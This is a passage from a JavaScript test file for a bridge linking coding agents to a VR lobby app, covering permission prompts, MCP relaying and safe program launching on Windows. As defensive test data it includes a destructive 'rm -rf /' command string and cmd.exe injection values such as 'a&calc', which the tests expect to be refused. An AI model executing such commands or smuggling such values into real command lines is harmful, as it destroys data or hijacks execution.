    },
    { cwd: root, uiDir: ui },
  );
  assert.ok('ask' in d);
  const { ask, optionIds } = d;
  assert.equal(ask.kind, 'execute');
  assert.ok(ask.title.startsWith('Run a thing ttt') && ask.title.length <= 200);
  assert.ok(ask.detail.length <= 8 && ask.detail.every((line) => line.length <= 200 && !/[\u0000-\u001F\u200B\u202E]/.test(line)));
  assert.ok(ask.detail[0].startsWith('command: bash -c echo ccc'));
  assert.ok(ask.detail.some((line) => line.includes('; rm -rf /')), 'the end of a long command is shown, not cut off');
  assert.ok(ask.detail.some((line) => /characters not shown/.test(line)));
  assert.ok(ask.detail.includes('in: ui'));
  assert.deepEqual(ask.detail.slice(3), ['file: ui/f0.json', 'file: ui/f1.json', 'in: ui', 'description: "ignored"', 'not shown: 18 more files']);
  assert.deepEqual(ask.options.map((o) => [o.id, o.kind]), [['o1', 'allow_once'], ['o2', 'reject_always']]);
  assert.ok(ask.options[0].name.length <= 60 && !ask.options[0].name.includes('\u202E'));
  assert.equal(ask.options[1].name, 'reject always');
  assert.equal(optionIds.get('o1'), 'x\u0000'.repeat(100), 'the agent gets its own id back, whatever it is');
  assert.equal(optionIds.get('o2'), 'no');

  // Nothing usable at all still makes a question.
  const empty = await decidePermission(null, { cwd: root, uiDir: ui });
  assert.ok('ask' in empty);
  assert.deepEqual([empty.ask.kind, empty.ask.detail, empty.ask.options], ['other', ['The agent gave no details of what it would do.'], []]);
  assert.ok(empty.ask.title);
});

test('the bridge\'s tools are offered over HTTP to an agent that can, else through the go-between, whose command line holds no secret', () => {
  const servers = mcpServersFor({ port: 4321, bridgeBin: '/x/bin/lobby-bridge.js', query: 'name=Builder' });
  assert.deepEqual(servers({ mcpCapabilities: { http: true } }), [{ type: 'http', name: 'vr-lobby', url: 'http://127.0.0.1:4321/mcp?name=Builder', headers: [] }]);
  const stdio = [{ name: 'vr-lobby', command: process.execPath, args: ['/x/bin/lobby-bridge.js', '--mcp-stdio', '--url', 'http://127.0.0.1:4321/mcp'], env: [{ name: 'LOBBY_MCP_QUERY', value: 'name=Builder' }] }];
  assert.deepEqual(servers({ mcpCapabilities: { sse: true } }), stdio);
  assert.deepEqual(servers({}), stdio);
  assert.deepEqual(mcpServersFor({ port: 1, bridgeBin: '/b' })({}), [{ name: 'vr-lobby', command: process.execPath, args: ['/b', '--mcp-stdio', '--url', 'http://127.0.0.1:1/mcp'], env: [] }]);
});

test('the go-between passes MCP between stdio and a running bridge, and leaves when its agent does', async () => {
  const bridge = await startBridge({ port: 0, origins: ['http://localhost:5173'], token: 'test-token', requestTimeoutMs: 200 });
  const transport = new StdioClientTransport({
    command: process.execPath,
    args: [fileURLToPath(new URL('../bin/lobby-bridge-mcp-stdio.js', import.meta.url)), '--mcp-stdio', '--url', `http://127.0.0.1:${bridge.port}/mcp`],
    stderr: 'pipe',
  });
  const mcp = new Client({ name: 'go-between-test', version: '1.0.0' });
  try {
    await mcp.connect(transport);
    assert.equal(mcp.getServerVersion()?.name, 'vr-lobby');
    const { tools } = await mcp.listTools();
    assert.ok(tools.some((t) => t.name === 'world_get'), 'the bridge\'s own tools');
    // A call goes all the way to the bridge and its answer all the way back: there is no page.
    const answer = await mcp.callTool({ name: 'world_get', arguments: {} });
    assert.equal(answer.isError, true);
    assert.match(JSON.stringify(answer.content), /page/i);
    const pid = /** @type {number} */ (transport.pid);
    await mcp.close();
    await gone(pid);
  } finally {
    await mcp.close().catch(() => {});
    await bridge.close();
  }
});

test('the go-between tells its agent when there is no bridge', async () => {
  const transport = new StdioClientTransport({
    command: process.execPath,
    args: [fileURLToPath(new URL('../bin/lobby-bridge-mcp-stdio.js', import.meta.url)), '--url', 'http://127.0.0.1:9/mcp'],
    stderr: 'pipe',
  });
  const mcp = new Client({ name: 'go-between-test', version: '1.0.0' });
  await assert.rejects(mcp.connect(transport), /could not be reached/);
  await mcp.close().catch(() => {});
});

/** Resolves once a process is gone. @param {number} pid */
async function gone(pid) {
  for (let i = 0; i < 200; i++) {
    try {
      process.kill(pid, 0);
    } catch {
      return;
    }
    await new Promise((resolve) => setTimeout(resolve, 10));
  }
  assert.fail(`process ${pid} is still running`);
}

test('a command is called after its program, or after what a launcher starts', () => {
  for (const [command, name] of [
    ['opencode acp', 'opencode'],
    ['/opt/x/my-agent.exe --acp', 'my-agent'],
    ['node x.js', 'x'],
    ['"C:/Program Files/nodejs/node.exe" --inspect tools/helper.mjs --acp', 'helper'],
    ['npx -y opencode-ai@1.2.3 acp', 'opencode-ai'],
    ['npx.cmd -y @scope/codex-acp@latest', 'codex-acp'],
    ['python3.12 -m my_agent', 'my_agent'],
    ['uv tool run some-agent', 'some-agent'],
    ['bunx --bun thing', 'thing'],
    ['node', 'Agent'],
    ['node --version', 'Agent'],
    [`/bin/${'x'.repeat(60)}`, `${'x'.repeat(23)}…`],
  ]) assert.equal(nameOfCommand(splitCommandLine(command)), name, command);
  assert.equal(nameOfCommand(null), 'Agent');
  assert.equal(nameOfAgent({ name: '@agentclientprotocol/claude-agent-acp', title: 'Claude Agent' }), 'Claude Agent');
  assert.equal(nameOfAgent({ name: '@agentclientprotocol/claude-agent-acp', title: '\u200B' }), 'claude-agent-acp');
  for (const none of [undefined, null, 7, 'x', {}, { name: 7, title: [] }]) assert.equal(nameOfAgent(none), '');
});

/** A Windows computer with these files. @param {string[]} files @param {Record<string, string>} [more] */
const windows = (files, more = {}) => ({
  platform: /** @type {const} */ ('win32'),
  cwd: 'C:\\work',
  env: { Path: '"C:\\Program Files\\nodejs";.;relative;;C:\\tools', ComSpec: 'C:\\Windows\\system32\\cmd.exe', ...more },
  exists: (/** @type {string} */ path) => files.some((f) => f.toLowerCase() === path.toLowerCase()),
});

test('Windows: a program is looked up, and an npm shim goes through cmd.exe in one quoted line', () => {
  const node = 'C:\\Program Files\\nodejs\\';
  const pc = windows([`${node}npx`, `${node}npx.cmd`, `${node}node.exe`, 'C:\\tools\\both.exe', 'C:\\tools\\both.cmd', 'C:\\tools\\odd.js', 'C:\\work\\planted.exe', 'C:\\work\\bin\\own.bat']);
  assert.deepEqual(planLaunch(['npx', '-y', '@scope/agent@1', 'a b', '', 'x=1,(2)', 'C:\\my dir\\'], pc), {
    file: 'C:\\Windows\\system32\\cmd.exe',
    args: ['/d', '/s', '/c', `""${node}npx.cmd" -y @scope/agent@1 "a b" "" "x=1,(2)" "C:\\my dir\\\\""`],
    windowsVerbatimArguments: true,
  });
  // Programs are started directly, with their arguments as they are.
  assert.deepEqual(planLaunch(['node', 'x.js', '100% & "more"'], pc), { file: `${node}node.exe`, args: ['x.js', '100% & "more"'] });
  assert.equal(planLaunch(['NODE.EXE'], pc).file, `${node}NODE.EXE`);
  assert.equal(planLaunch(['both'], pc).file, 'C:\\tools\\both.exe');
  assert.equal(planLaunch(['both'], { ...pc, env: { ...pc.env, PATHEXT: '.CMD;.JS;.EXE' } }).args[3], '""C:\\tools\\both.cmd""');
  assert.equal(planLaunch(['bin\\own'], pc).args[3], '""C:\\work\\bin\\own.bat""');
  assert.equal(planLaunch(['npx'], { ...pc, env: { PATH: 'C:\\Program Files\\nodejs', SystemRoot: 'D:\\Win' } }).file, 'D:\\Win\\System32\\cmd.exe');
  // Not from the directory the agent writes in, and nothing only a shell could start.
  for (const name of ['planted', 'odd', 'odd.js', 'nothing']) assert.throws(() => planLaunch([name], pc), { code: 'not_found', message: `"${name}" was not found on this computer.` });
  // Elsewhere nothing is looked up or changed.
  assert.deepEqual(planLaunch(['npx', '%x%'], { ...pc, platform: 'linux' }), { file: 'npx', args: ['%x%'] });
  assert.deepEqual(taskkillCommand(42, { SYSTEMROOT: 'C:\\Windows' }), ['C:\\Windows\\System32\\taskkill.exe', ['/PID', '42', '/T', '/F']]);
});

test('Windows: what cmd.exe could take for more than text is refused, not escaped', () => {
  const pc = windows(['C:\\tools\\a.cmd', 'C:\\R&D\\b.cmd']);
  for (const bad of ['%PATH%', 'a^b', 'a&calc', 'a|b', '<x', '>x', 'say "hi"', 'hi!', 'a\nb', 'a\rb', '\0', '\u001A']) {
    assert.throws(() => planLaunch(['a', bad], pc), { code: 'unsafe', message: /cannot be passed safely/ }, JSON.stringify(bad));
  }
  assert.throws(() => planLaunch(['C:\\R&D\\b.cmd'], pc), { code: 'unsafe' });
  // What does pass is read back unchanged, by the rule the lobby's helper quotes by.
  for (const value of ['', 'a b', 'a\tb', 'C:\\x\\', 'C:\\x y\\', "it's", '(a);b,c=d', '--k=v', 'é ü']) {
    assert.deepEqual(readCommandLine(quoteForCmd(value)), [value]);
    if (/\s/.test(value) || value === '') assert.equal(quoteForCmd(value), winArgument(value));
  }
});

test('whether a command could be started is told beforehand', () => {
  const there = (/** @type {string} */ path) => ['/usr/bin/agent', '/work/bin/own'].includes(path);
  const on = { platform: /** @type {const} */ ('linux'), env: { PATH: '/bin:/usr/bin' }, cwd: '/work', exists: there };
  for (const ok of ['agent', '/usr/bin/agent', './bin/own']) checkLaunch([ok], on);
  for (const no of ['other', '/usr/agent', 'own']) assert.throws(() => checkLaunch([no], on), { code: 'not_found' });
  checkLaunch([process.execPath], { cwd: '/' });
  assert.throws(() => checkLaunch(['a', '%x%'], windows(['C:\\tools\\a.cmd'])), { code: 'unsafe' });
});
